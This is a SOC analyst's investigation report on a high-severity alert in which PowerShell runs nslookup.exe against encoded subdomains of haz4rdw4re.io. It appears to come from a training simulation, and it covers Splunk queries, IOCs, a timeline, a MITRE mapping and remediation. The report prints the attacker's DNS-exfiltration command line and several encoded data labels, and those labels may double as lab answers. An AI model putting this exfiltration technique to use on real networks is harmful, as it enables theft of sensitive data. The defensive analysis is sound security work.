# Alert 1030 – Suspicious Parent Child Relationship

## 1. Alert Overview

| Field | Details |
|---|---|
| Alert ID | 1030 |
| Alert Name | Suspicious Parent Child Relationship |
| Severity | High |
| Category | Process |
| Alert Status | Awaiting Investigation / Pending Containment |
| Timestamp | Dec 3rd 2026 at 06:57 |
| Event Timestamp | 12/03/2026 06:55:39.923 |
| Data Source | Sysmon |
| Event ID | 1 – Process Create |
| Host | `win-3450` |
| User | `michael.ascot` |
| Process | `nslookup.exe` |
| Process PID | `5704` |
| Parent Process | `powershell.exe` |
| Parent PID | `3728` |
| Destination Domain | `haz4rdw4re.io` |

## 2. Alert Description

The alert detected an uncommon parent-child process relationship in which `powershell.exe` launched `nslookup.exe`.

The command-line argument contains an encoded-looking subdomain of `haz4rdw4re.io`:

```cmd
"C:\Windows\system32\nslookup.exe" AdAAAAHQAAAEludmVzdG9yUHJlc2Vu.haz4rdw4re.io
```

The process was executed from:

```text
C:\Users\michael.ascot\downloads\exfiltration\
```

Although `nslookup.exe` is a legitimate Windows DNS diagnostic utility, its repeated execution by PowerShell with changing encoded-looking subdomains is suspicious, particularly in the context of earlier activity involving sensitive network-share access and local data staging.

## 3. Initial Triage

**Initial Observations:**

- A PowerShell process (PID `3728`) launched `nslookup.exe` (PID `5704`).
- The command queried a subdomain of `haz4rdw4re.io`.
- The subdomain contains an encoded-looking string: `AdAAAAHQAAAEludmVzdG9yUHJlc2Vu`.
- The working directory explicitly references an `exfiltration` folder.
- Multiple similar `nslookup.exe` executions were observed in related alerts.
- The activity correlates with previous PowerView-related activity and access to the `SSF-FinancialRecords` network share.

**Entities Identified:**

| Entity Type | Value | Description |
|---|---|---|
| Host | `win-3450` | Endpoint where the activity occurred |
| User | `michael.ascot` | Associated user account |
| Parent Process | `powershell.exe` | Parent process responsible for launching the DNS utility |
| Parent PID | `3728` | PowerShell process identifier |
| Child Process | `nslookup.exe` | DNS query utility |
| Child PID | `5704` | Process identifier for this execution |
| Domain | `haz4rdw4re.io` | Domain used in the DNS query |
| Working Directory | `C:\Users\michael.ascot\downloads\exfiltration\` | Directory associated with the suspicious activity |

## 4. SIEM Investigation

**Investigation Objective:**

Determine whether the PowerShell-launched DNS queries represent an attempt to transfer staged sensitive information outside the environment through DNS.

**Suggested SIEM Queries (Splunk SPL):**

**Query 1 – Search for the specific process execution**

```spl
index=* host.name="win-3450" event.code=1
process.name="nslookup.exe"
process.pid=5704
| table @timestamp host.name user.name process.name process.pid
        process.parent.name process.parent.pid process.command_line
        process.working_directory
```

**Query 2 – Identify other DNS utility executions from the same PowerShell process**

```spl
index=* host.name="win-3450" event.code=1
process.name="nslookup.exe"
process.parent.pid=3728
| table @timestamp process.name process.pid
        process.parent.name process.parent.pid
        process.command_line process.working_directory
| sort @timestamp
```

**Query 3 – Search for queries involving the suspicious domain**

```spl
index=* "haz4rdw4re.io"
| table _time host.name process.name process.command_line
        dns.question.name source.ip destination.ip
| sort _time
```

**Query 4 – Investigate PowerShell activity on the affected endpoint**

```spl
index=* host.name="win-3450"
process.name="powershell.exe"
process.pid=3728
| table _time user.name process.pid process.parent.name
        process.command_line process.working_directory
```

**Query Explanation:**

- Query 1 identifies the specific `nslookup.exe` process and its command-line arguments.
- Query 2 searches for other DNS utility executions associated with PowerShell PID `3728`.
- Query 3 searches available telemetry for communications involving `haz4rdw4re.io`.
- Query 4 investigates the parent PowerShell process to identify the commands or scripts responsible for launching the DNS queries.

*Note: These are proposed investigation queries, not confirmed executed searches. Field names and index patterns may need adjustment to match the available Splunk data.*

**Findings:**

- Sysmon Event ID 1 confirms that PowerShell launched `nslookup.exe` with a query argument containing an encoded-looking subdomain.
- The child process has a distinct PID (`5704`) but shares parent PowerShell PID `3728` with the other related DNS-query alerts.
- The working directory is the same exfiltration-themed directory associated with the previous executions.
- The query string is consistent with the broader pattern of changing, encoded-looking DNS labels.
- The event supports the suspected DNS-based exfiltration activity, but does not independently prove that the DNS request resolved successfully or that data reached an external destination.

**Relevant Log Events:**

| Timestamp | Event Type | Source | Description |
|---|---|---|---|
| 12/03/2026 06:55:39.923 | Process Create | Sysmon EID 1 | PowerShell PID `3728` launched `nslookup.exe` PID `5704` with an encoded-looking subdomain |
| 12/03/2026 06:55:39.923 | Related Process Activity | Sysmon EID 1 | Other `nslookup.exe` executions were reported under the same PowerShell parent PID in Alerts 1026–1029 |

## 5. IOC Analysis

**Indicators Identified:**

| Indicator Type | Indicator | Analysis / Reputation |
|---|---|---|
| Domain | `haz4rdw4re.io` | Suspicious domain associated with repeated encoded-looking DNS queries in this incident |
| Process | `nslookup.exe` | Legitimate Windows utility used in an unusual execution context |
| Parent Process | `powershell.exe` | Launched multiple DNS utility processes |
| Parent PID | `3728` | Shared parent process across related alerts |
| Child PID | `5704` | Process identifier associated with Alert 1030 |
| Directory | `C:\Users\michael.ascot\downloads\exfiltration\` | Suspicious staging-related working directory |
| DNS Label | `AdAAAAHQAAAEludmVzdG9yUHJlc2Vu` | Encoded-looking subdomain label; exact contents are not verified |

**TryDetectThis Analysis:**

- Indicator: `haz4rdw4re.io`
- Threat Score: Not provided
- Verdict: Not independently verified
- Additional Details: The domain is suspicious based on its role in the observed sequence of repeated DNS queries. No external reputation result was supplied.

**IOC Analysis Summary:**

The repeated DNS queries to `haz4rdw4re.io`, each containing changing encoded-looking subdomains, suggest possible DNS tunneling or data exfiltration.

The string `AdAAAAHQAAAEludmVzdG9yUHJlc2Vu` resembles an encoded data fragment. Its exact decoded content and relationship to any source file have not been established.

The domain and associated endpoint activity should be investigated as potential indicators of compromise.

## 6. Attack Timeline

| Time | Event | Description |
|---|---|---|
| 12/03/2026 06:51:59.923 | PowerView file creation – Alert 1020 | PowerShell-related file creation was detected in the user's Downloads directory. |
| 12/03/2026 06:53:54.923 | Network drive mapping – Alert 1022 | PowerShell launched `net.exe` to map `\\FILESRV-01\SSF-FinancialRecords` to drive `Z:`. |
| 12/03/2026 06:54:41.923 | Data staging – Alert 1023 | PowerShell launched Robocopy to copy contents from `Z:` into a local directory named `exfiltration`. |
| 12/03/2026 06:54:52.923 | Network drive disconnection – Alert 1024 | The mapped `Z:` drive was disconnected. |
| 12/03/2026 06:55:39.923 | DNS query – Alert 1025 | PowerShell launched `nslookup.exe` with an encoded-looking subdomain of `haz4rdw4re.io`. |
| 12/03/2026 06:55:39.923 | DNS query – Alert 1026 | Another `nslookup.exe` execution was detected (PID `3952`). |
| 12/03/2026 06:55:39.923 | DNS query – Alert 1027 | Another `nslookup.exe` execution was detected (PID `5432`). |
| 12/03/2026 06:55:39.923 | DNS query – Alert 1028 | Another `nslookup.exe` execution was detected (PID `3800`). |
| 12/03/2026 06:55:39.923 | DNS query – Alert 1029 | Another `nslookup.exe` execution was detected (PID `6604`). |
| 12/03/2026 06:55:39.923 | DNS query – Alert 1030 | PowerShell launched `nslookup.exe` PID `5704` with the label `AdAAAAHQAAAEludmVzdG9yUHJlc2Vu.haz4rdw4re.io`. |

*Note: The DNS process events share the same supplied Sysmon timestamp. Their exact execution order cannot be established from these timestamps alone.*

## 7. Investigation Findings

**Summary of Findings:**

- PowerShell PID `3728` launched multiple instances of `nslookup.exe`.
- The DNS queries used different encoded-looking subdomains of `haz4rdw4re.io`.
- Alert 1030 identifies another distinct child process, PID `5704`.
- The process was executed from a directory explicitly named `exfiltration`.
- The activity follows suspicious PowerView-related file creation and access to a sensitive financial records share.
- Previous Robocopy activity indicates that files may have been staged locally before the DNS-query sequence.
- The combined behavior strongly suggests attempted DNS-based data exfiltration.

**Affected Entities:**

| Entity | Details |
|---|---|
| Endpoint | `win-3450` |
| User Account | `michael.ascot` |
| Parent Process | `powershell.exe` – PID `3728` |
| Child Process | `nslookup.exe` – PID `5704` |
| Destination Domain | `haz4rdw4re.io` |
| Working Directory | `C:\Users\michael.ascot\downloads\exfiltration\` |
| Network Share | `\\FILESRV-01\SSF-FinancialRecords` |
| Related Activity | PowerView file creation, network-share mapping, Robocopy staging, repeated DNS queries |

**Attacker's Objectives:**

The suspected objective is to collect sensitive financial records from the network share, stage the files locally, and transfer data outside the environment through DNS queries.

The use of encoded-looking subdomains may be intended to conceal transferred data within DNS traffic or bypass conventional network monitoring controls.

Successful data exfiltration and the exact contents of the transmitted data remain to be verified.

## 8. Alert Classification

**Classification:** TRUE POSITIVE

**Reason for Classification:**

This alert is classified as a True Positive because PowerShell launched `nslookup.exe` with an encoded-looking subdomain of `haz4rdw4re.io` from a directory named `exfiltration`.

The event is consistent with multiple related DNS-query executions using different encoded-looking subdomains. It also correlates with earlier suspicious PowerView-related activity, access to the `SSF-FinancialRecords` network share, and Robocopy staging.

The combined evidence strongly indicates malicious DNS-query activity consistent with attempted data exfiltration rather than ordinary DNS troubleshooting.

## 9. Escalation Decision

**Escalation Required:** YES

**Reason:**

This alert is part of a high-priority incident involving suspected collection and exfiltration of sensitive financial information.

The sequence of PowerShell execution, sensitive network-share access, local staging, and repeated DNS queries to a suspicious external domain indicates a potential data breach.

Immediate incident response is required to contain the affected endpoint, determine what information may have been transferred, and identify any additional compromised systems.

## 10. Recommended Remediation Actions

1. **Isolate the affected endpoint:** Immediately isolate `win-3450` from the network while preserving forensic evidence.
2. **Block suspicious infrastructure:** Block and investigate `haz4rdw4re.io` and related indicators at DNS, firewall, and proxy layers.
3. **Preserve forensic evidence:** Collect Sysmon, PowerShell, Windows Security, DNS, firewall, and proxy logs.
4. **Investigate staged files:** Examine `C:\Users\michael.ascot\downloads\exfiltration\` and identify files accessed or copied.
5. **Analyze DNS payloads:** Recover complete DNS query logs and determine whether the encoded-looking labels contain file contents or other sensitive information.
6. **Review network-share activity:** Audit access to `\\FILESRV-01\SSF-FinancialRecords` and identify files accessed or copied by the affected account.
7. **Investigate PowerShell execution:** Examine PID `3728`, PowerShell command history, scripts, and related process activity.
8. **Search for additional affected systems:** Identify other endpoints communicating with `haz4rdw4re.io`.
9. **Secure user credentials:** Reset credentials associated with `michael.ascot` if compromise or credential exposure is suspected.
10. **Conduct a broader compromise assessment:** Investigate persistence, privilege escalation, lateral movement, and additional malicious tools.

## 11. MITRE ATT&CK Mapping

| Tactic | Technique ID | Technique Name | Relevance |
|---|---|---|---|
| Execution | T1059.001 | PowerShell | PowerShell PID `3728` launched the suspicious DNS utility processes. |
| Command and Control | T1071.004 | Application Layer Protocol: DNS | DNS was used to send queries containing changing encoded-looking subdomains. |
| Exfiltration | T1048.003 | Exfiltration Over Unencrypted Non-C2 Protocol | Potentially applicable if evidence confirms that DNS was used to transfer data outside the environment outside an established C2 channel. |
| Exfiltration | T1041 | Exfiltration Over C2 Channel | Conditional mapping if the DNS activity is confirmed to be part of an established command-and-control channel. |
| Command and Control | T1572 | Protocol Tunneling | Conditional mapping if DNS tunneling is confirmed through DNS logs or network traffic analysis. |
| Collection | T1039 | Data from Network Shared Drive | Relevant to the preceding activity involving the financial records network share. |
| Collection | T1074.001 | Local Data Staging | Relevant to the preceding Robocopy activity that staged files in the local exfiltration directory. |

## 12. Final Case Report

**Time of Activity:**

12/03/2026 06:55:39.923

**List of Affected Entities:**

- Host: `win-3450`
- User: `michael.ascot`
- Parent Process: `powershell.exe` (PID `3728`)
- Child Process: `nslookup.exe` (PID `5704`)
- Destination Domain: `haz4rdw4re.io`
- Working Directory: `C:\Users\michael.ascot\downloads\exfiltration\`
- Related Network Share: `\\FILESRV-01\SSF-FinancialRecords`
- Related Alerts: 1020, 1022, 1023, 1024, 1025, 1026, 1027, 1028, and 1029

**Reason for Classification:**

The alert is classified as a True Positive because PowerShell launched another `nslookup.exe` process with an encoded-looking DNS query directed at `haz4rdw4re.io`.

This behavior is consistent with the repeated DNS-query pattern observed in the previous alerts. The suspicious working directory and correlation with sensitive network-share access and local file staging provide additional evidence of attempted DNS-based data exfiltration.

**Reason for Escalation:**

The activity indicates a likely attempt to transfer sensitive information outside the organization's environment through DNS. The potential exposure of financial records makes this a high-priority security incident requiring immediate containment and forensic investigation.

**Recommended Remediation Actions:**

- Isolate `win-3450`.
- Block and investigate `haz4rdw4re.io`.
- Preserve endpoint and network forensic evidence.
- Investigate the staged files and determine their contents.
- Analyze DNS logs to reconstruct the suspected transfer.
- Review financial-share access logs.
- Investigate PowerShell PID `3728` and its execution history.
- Search the environment for additional systems communicating with the suspicious domain.
- Reset affected credentials if compromise is confirmed or suspected.
- Assess the environment for persistence and lateral movement.

**List of Attack Indicators:**

- **IP Addresses:** Not provided.
- **Domains:** `haz4rdw4re.io`
- **URLs:** Not provided.
- **File Names:** PowerView-related file (exact filename/path requires verification); staged files not individually identified.
- **File Hashes:** Not provided.
- **Processes:** `powershell.exe`, `nslookup.exe`
- **Process IDs:** PowerShell PID `3728`; `nslookup.exe` PID `5704`
- **Working Directory:** `C:\Users\michael.ascot\downloads\exfiltration\`
- **DNS Query Label:** `AdAAAAHQAAAEludmVzdG9yUHJlc2Vu`
- **Related DNS Labels:** `UEsDB...`, `8AAAAbAAAAQ2xpZW50UG9ydGZvbGlv...`, `U3VtbWFyeS...`, `AFBLAw...`, `VEhNez...`, and `RmYj...`
- **Related Network Share:** `\\FILESRV-01\SSF-FinancialRecords`

## 13. Alert Resolution

| Field | Result |
|---|---|
| Final Classification | TRUE POSITIVE |
| Escalation | Yes |
| Case Report Submitted | Yes |
| Endpoint Containment | Recommended – confirmation pending |
| Domain Blocking | Recommended – confirmation pending |
| Data Exfiltration | Suspected – successful transfer not independently confirmed |
| Alert Closed | No – pending containment and forensic investigation |

**Investigation Conclusion:**

Alert 1030 confirms another suspicious execution of `nslookup.exe` by PowerShell PID `3728` on endpoint `win-3450`. The command contains an encoded-looking subdomain of `haz4rdw4re.io`, and the process runs from the local `exfiltration` directory.

When correlated with Alerts 1020 and 1022–1029, this event contributes to a broader attack sequence involving suspicious PowerView-related activity, access to the `SSF-FinancialRecords` network share, local data staging through Robocopy, and repeated DNS queries containing changing encoded-looking strings.

The overall behavior strongly indicates an attempted DNS-based data exfiltration operation. The alert is therefore classified as a **TRUE POSITIVE** and requires escalation.

Immediate containment and forensic investigation are recommended. The incident should remain open until the organization determines what data was staged, whether any information was successfully transferred, and whether other systems or accounts were compromised.